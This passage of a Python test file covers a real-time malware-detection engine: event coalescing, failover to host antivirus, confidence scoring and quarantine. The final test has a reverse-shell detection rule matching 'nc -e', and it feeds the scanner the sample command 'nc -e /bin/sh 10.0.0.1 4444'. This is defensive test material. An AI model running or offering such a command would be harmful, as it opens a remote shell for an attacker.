    bus = EventBus(lane_capacity={LANE_FILESYSTEM: 10}, coalesce_window_s=1.0)
    assert bus.publish(LANE_FILESYSTEM, "created", "/a/b.py") is True
    assert bus.publish(LANE_FILESYSTEM, "modified", "/a/b.py") is True
    items = bus.drain()
    assert [item.kind for item in items] == ["created", "modified"]


def test_arbiter_hysteresis_and_flap_safety() -> None:
    from tauhaulity.realtime.arbiter import OverlapArbiter
    from tauhaulity.realtime.config import (
        DISPOSITION_ACTIVE_FALLBACK,
        DISPOSITION_YIELDED_TO_HOST,
    )

    alive = [False]
    caps = HostCapabilities(
        layers={
            LAYER_FS_WATCHER: ExternalLayerSpec(
                owner="host-av",
                health_probe=lambda: alive[0],
                failover_grace_s=2.0,
            )
        }
    )
    arbiter = OverlapArbiter(
        RealtimeConfig(host_capabilities=caps, enabled_layers=[LAYER_FS_WATCHER]),
        hysteresis_s=10.0,
    )
    arbiter.resolve(now=0.0)
    arbiter.resolve(now=2.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_FALLBACK
    alive[0] = True
    arbiter.resolve(now=100.0)
    # Recovery happened at 100.0, so at 105.0 hysteresis must still hold.
    arbiter.resolve(now=105.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_FALLBACK
    # Flap back to unhealthy must keep fallback active (not drop to standby).
    alive[0] = False
    arbiter.resolve(now=106.0)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_ACTIVE_FALLBACK
    # Sustained recovery past 10s hysteresis yields back to host.
    alive[0] = True
    arbiter.resolve(now=110.0)
    arbiter.resolve(now=120.5)
    assert arbiter.state(LAYER_FS_WATCHER).disposition == DISPOSITION_YIELDED_TO_HOST


def test_family_summary_counts_by_family_and_describe_states() -> None:
    from tauhaulity.realtime.arbiter import OverlapArbiter, describe_states, spec_for, summarize_specs
    from tauhaulity.realtime.confidence import family_summary

    result = ConfidenceEngine().score(
        [
            Signal("rule_a", "entropy_profiles", 0.4),
            Signal("rule_b", "entropy_profiles", 0.5),
            Signal("rule_c", "hash_iocs", 0.3),
        ]
    )
    assert family_summary(result) == {"entropy_profiles": 2, "hash_iocs": 1}

    caps = HostCapabilities(
        layers={LAYER_FS_WATCHER: ExternalLayerSpec(owner="host-av", failover_grace_s=1.0)}
    )
    assert summarize_specs(caps) == (LAYER_FS_WATCHER,)
    assert spec_for(caps, LAYER_FS_WATCHER) is not None
    arbiter = OverlapArbiter(RealtimeConfig(host_capabilities=caps))
    summary = describe_states(arbiter.resolve())
    assert "FS_WATCHER=YIELDED_TO_HOST(host-av)" in summary


def test_responder_async_mode_and_multi_root_quarantine(tmp_path: Path) -> None:
    from tauhaulity.realtime.responder import ActionResponder

    root_a = tmp_path / "root_a"
    root_b = tmp_path / "root_b"
    root_a.mkdir()
    root_b.mkdir()
    note = root_b / "plain.txt"
    note.write_text("not quarantine eligible\n", encoding="utf-8")

    responder = ActionResponder(RealtimeConfig(roots=[root_a, root_b]))
    result = ConfidenceEngine().score(
        [Signal("hash_known_malicious", "hash_iocs", 1.0, severity="critical")]
    )
    event, action = responder.respond(
        result=result, target=str(note), path=note, enforce=False
    )
    assert action.blocked is False
    assert event.blocked is False
    assert action.action == ACTION_ALERTED
    assert responder._containing_root(note) == root_b.resolve()


def test_reconcile_layers_and_worker_error_isolation(tmp_path: Path) -> None:
    alive = [True]
    caps = HostCapabilities(
        layers={
            LAYER_FS_WATCHER: ExternalLayerSpec(
                owner="host-av", health_probe=lambda: alive[0], failover_grace_s=0.01
            )
        }
    )
    engine = RealtimeEngine(
        RealtimeConfig(roots=[tmp_path], host_capabilities=caps, assert_on_block=False)
    )
    engine.start()
    try:
        assert LAYER_FS_WATCHER in engine.health().yielded_layers
        engine._reconcile_layers()
        assert LAYER_FS_WATCHER in engine.health().yielded_layers
        alive[0] = False
        engine._reconcile_layers()
        import time

        time.sleep(0.02)
        engine._reconcile_layers()
        assert LAYER_FS_WATCHER in engine.health().active_layers
        # Lifetime counter and read-only health fields stay consistent.
        assert engine.health().definitions_tampered is False
        assert engine.metrics().subscriber_dropped == 0
    finally:
        engine.stop()


def test_command_scanner_honors_disabled_definition_override(tmp_path: Path) -> None:
    engine = RealtimeEngine(RealtimeConfig(roots=[tmp_path], assert_on_block=False))
    engine.start()
    try:
        disabled = ThreatRule(
            rule_id="COMMAND_REVERSE_SHELL",
            family="package_and_command_iocs",
            confidence=0.96,
            severity="critical",
            match={"patterns": ["nc -e"]},
            enabled=False,
        )
        engine.update_definitions([disabled], version="0.7.0-custom")
        assert engine.scan_command("nc -e /bin/sh 10.0.0.1 4444") is None
        custom = ThreatRule(
            rule_id="COMMAND_REVERSE_SHELL",
            family="package_and_command_iocs",
            confidence=0.96,
            severity="critical",
            match={"patterns": ["custom-evil-shell"]},
            enabled=True,
        )
        engine.update_definitions([custom], version="0.7.0-custom2")
        event = engine.scan_command("run custom-evil-shell now")
        assert event is not None
        assert "reverse_shell_command" in event.matched_rules
    finally:
        engine.stop()
